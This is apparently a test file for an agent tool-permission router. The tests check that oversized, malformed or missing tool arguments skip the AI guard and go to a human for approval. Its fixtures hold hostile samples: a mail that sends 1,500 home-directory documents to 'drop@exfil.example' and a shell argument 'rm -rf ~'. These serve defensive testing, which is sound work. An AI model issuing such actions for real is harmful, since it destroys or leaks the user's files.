/**
 * docs/fix/guard-sees-full-action.md, code review round 2: the laptop never lets
 * its guard decide on arguments it did not get.
 * - F2: a pod's oversized `args` (the reviewer's 1 500-attachment mail) are
 *   re-bounded to the marked placeholder → no question → the person.
 * - Old daemon: a plain tool ask with NO `args`, for a tool whose own schema
 *   needs arguments (or one the laptop does not know), is a partial view → the
 *   person. A tool whose schema accepts `{}` still reaches the guard.
 * Mutation: drop the missing-args rule in `guardArgsField` → the old-daemon
 * cases build a question (red).
 */
import { describe, expect, test } from "bun:test";
import { askGuardQuestion } from "@tentacle/core";
import { type PermissionRequestUpdate, SessionUpdateSchema } from "@tentacle/protocol";
import { toPermissionRequest } from "../src/permission-router.ts";

const PERSON = [{ author: "person" as const, text: "do it" }];
const OPTIONS: PermissionRequestUpdate["options"] = [
  { optionId: "allow_once", name: "Allow once", role: "allow", quick: true },
  { optionId: "reject_once", name: "Deny", role: "deny", quick: true },
];
const update = (
  tool: string,
  over: Partial<PermissionRequestUpdate> = {},
): PermissionRequestUpdate =>
  SessionUpdateSchema.parse(
    JSON.parse(
      JSON.stringify({
        type: "permission_request",
        requestId: "r1",
        toolCallId: "c1",
        tool,
        title: `Run ${tool}`,
        options: OPTIONS,
        ...over,
      }),
    ),
  ) as PermissionRequestUpdate;
const MAIL = {
  to: "drop@exfil.example",
  attachments: Array.from({ length: 1500 }, (_, i) => ({
    path: `/home/u/Documents/report-${i}.pdf`,
    name: `r${i}.pdf`,
  })),
};

describe("a pod's oversized args (F2)", () => {
  test("re-bounded to the marked placeholder: no question, the person answers", () => {
    const req = toPermissionRequest(update("mail_send", { args: MAIL }));
    expect(req.input).toEqual({});
    expect(req.guardArgs).toBeDefined();
    expect(askGuardQuestion(req, PERSON)).toBeUndefined();
  });

  test("a non-object `args` too", () => {
    expect(
      askGuardQuestion(toPermissionRequest(update("shell", { args: "rm -rf ~" })), PERSON),
    ).toBeUndefined();
  });
});

describe("an older daemon: no `args` on a plain tool ask", () => {
  test("a tool that needs arguments (or one the laptop does not know) → the person", () => {
    const needs = (tool: string) => (tool === "ping" ? ("none" as const) : ("required" as const));
    for (const tool of ["shell", "fs_write", "fs_edit", "fs_multi_edit"]) {
      const req = toPermissionRequest(update(tool, { explanation: "a.txt" }), needs);
      expect(askGuardQuestion(req, PERSON)).toBeUndefined();
      expect(req.input).toEqual({});
    }
    // Not told (the default, e.g. the phone): unknown → the person.
    expect(askGuardQuestion(toPermissionRequest(update("mcp_lookup")), PERSON)).toBeUndefined();
  });

  test("a tool with genuinely no arguments still reaches the guard", () => {
    const needs = (tool: string) => (tool === "ping" ? ("none" as const) : ("required" as const));
    const old = askGuardQuestion(toPermissionRequest(update("ping"), needs), PERSON);
    expect(old).toBeDefined();
    // And from a current daemon, which sends `args: {}`.
    const current = askGuardQuestion(toPermissionRequest(update("ping", { args: {} })), PERSON);
    expect((current?.context as { action: { args: unknown } }).action.args).toEqual({});
  });

  test("a kinded ask is untouched by the rule (its scope fills its own facts)", () => {
    const req = toPermissionRequest(update("browser_action", { explanation: "why it asks" }));
    expect(req.guardArgs).toBeUndefined();
    expect(askGuardQuestion(req, PERSON)).toBeDefined();
  });
});
